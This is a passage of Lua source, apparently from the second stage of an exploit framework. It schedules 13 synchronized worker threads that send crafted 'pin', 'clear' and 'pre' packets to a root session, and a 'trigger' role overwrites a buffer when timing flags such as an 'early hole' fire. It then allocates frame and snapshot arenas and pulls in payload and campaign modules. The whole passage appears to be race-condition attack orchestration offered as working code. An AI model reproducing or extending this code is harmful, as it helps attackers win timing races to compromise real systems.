            -- Role 12 (trigger)
            steps[#steps + 1] = SLEEP(config.triggerInitialDelayNs or 2400000)
            steps[#steps + 1] = WAIT(gates.groupReleasedGate)
            if config.NATIVE_ACCOUNTING then
                local check_steps, check_indices = WAVE.build_native_check_steps(rt, config,
                    gates, pre_pkt, clear_pkt, pin_pkt, trigger_buf, root_session,
                    native_acct_pkt)
                local base = #steps
                for i = 1, #check_steps do
                    local step = check_steps[i]
                    for a = 1, 4 do
                        local arg = step.args[a]
                        if type(arg) == "table" and arg.result ~= nil then
                            step.args[a] = {result = arg.result + base, bits = arg.bits}
                        end
                    end
                    steps[base + i] = step
                end
                native_check = {}
                for k, v in pairs(check_indices) do
                    native_check[k] = v + base
                end
            end
            steps[#steps + 1] = WAIT(gates.guardLaunchedGate)
            steps[#steps + 1] = SLEEP(400000)
            steps[#steps + 1] = MCPY(gates.spacingDecision, gates.bottleneckFinished, 4)
            steps[#steps + 1] = WAIT(gates.bottleneckDoneGate)
            steps[#steps + 1] = MCPY(gates.sampledCompleted, gates.completedFlag, 4)
            steps[#steps + 1] = MCPY(gates.sampledEarlyHole, gates.earlyHole, 4)
            -- Dynamic 1-byte zero copy if any guard flag is non-zero
            steps[#steps + 1] = MCPY(trigger_buf, gates.zeroByte, {u32 = gates.sampledCompleted})
            steps[#steps + 1] = MCPY(trigger_buf, gates.zeroByte, {u32 = gates.sampledEarlyHole})
            steps[#steps + 1] = MCPY(trigger_buf, gates.zeroByte, {u32 = gates.spacingDecision})
        end

        if i == 9 then
            steps[#steps + 1] = TICK_CALL()
            pin_logical_idx = #steps -- 0-based logical index
            steps[#steps + 1] = SEND(pin_pkt, root_session)
            steps[#steps + 1] = TICK_CALL()

            steps[#steps + 1] = TICK_CALL()
            clear_logical_idx = #steps
            steps[#steps + 1] = SEND(clear_pkt, root_session)
            steps[#steps + 1] = TICK_CALL()

            steps[#steps + 1] = TICK_CALL()
            pre_logical_idx = #steps
            steps[#steps + 1] = SEND(pre_pkt, root_session)
            steps[#steps + 1] = TICK_CALL()
        end

        if i == 11 then
            steps[#steps + 1] = MCPY(gates.earlyHole, gates.bottleneckFinished, 4)
            steps[#steps + 1] = SIGNAL(gates.guardLaunchedGate)
        end

        steps[#steps + 1] = TICK_CALL()
        send_logical_idx[i + 1] = #steps -- 0-based logical index of role's main SEND
        steps[#steps + 1] = SEND(REQ[i + 1], role_handles[i + 1])
        steps[#steps + 1] = TICK_CALL()

        if i == 1 then
            steps[#steps + 1] = SETB(gates.bottleneckFinished, 1)
            steps[#steps + 1] = SIGNAL(gates.bottleneckDoneGate)
        end
        if i == 9 then
            steps[#steps + 1] = SIGNAL(gates.groupReleasedGate)
        end
        if i == 0 or (i >= 2 and i <= 8) or i == 10 or i == 11 then
            steps[#steps + 1] = SETB(gates.completedFlag, 1)
            steps[#steps + 1] = SETB(gates.roleDoneFlags + i, 1)
        end
        plans[i + 1] = steps
    end

    -- Allocate 13 worker frame arenas (0x10000 each) + 13 snapshot arenas
    local FRAME_LIMIT = 0x10000
    local frames_arena = rt.alloc_page(26 * FRAME_LIMIT)
    local workers = {}
    for i = 1, 13 do
        local base = frames_arena + (i - 1) * FRAME_LIMIT
        local snap = frames_arena + (13 + i - 1) * FRAME_LIMIT
        local slot = gates.pthreadSlots + (i - 1) * 16
        local built = rt.write_worker_frame(base, FRAME_LIMIT, plans[i], snap)
        workers[i] = {
            index    = i,
            base     = base,
            limit    = FRAME_LIMIT,
            snapshot = snap,
            slot     = slot,
            plans    = plans[i],
            proof    = built.proof,
            send_li  = send_logical_idx[i],
        }
    end

    return {
        workers           = workers,
        plans             = plans,
        sendLogicalIdx    = send_logical_idx,
        pinLogicalIdx     = pin_logical_idx,
        clearLogicalIdx   = clear_logical_idx,
        preLogicalIdx     = pre_logical_idx,
        roleHandles       = role_handles,
        framesArena       = frames_arena,
        frameLimit        = FRAME_LIMIT,
        nativeCheck       = native_check,
    }
end

-- Wave primitives (gate reset, frame restore, result readback, pthread create/join)
-- live in s2_wavecore.lua; wave analysis and the campaign loop live in s2_wave.lua.

-- ---------------------------------------------------------------------------
-- 4. Payload & Profile Configuration, Wave Analysis, Campaign & Alias
-- ---------------------------------------------------------------------------
require("s2_wave").attach(M)

return M
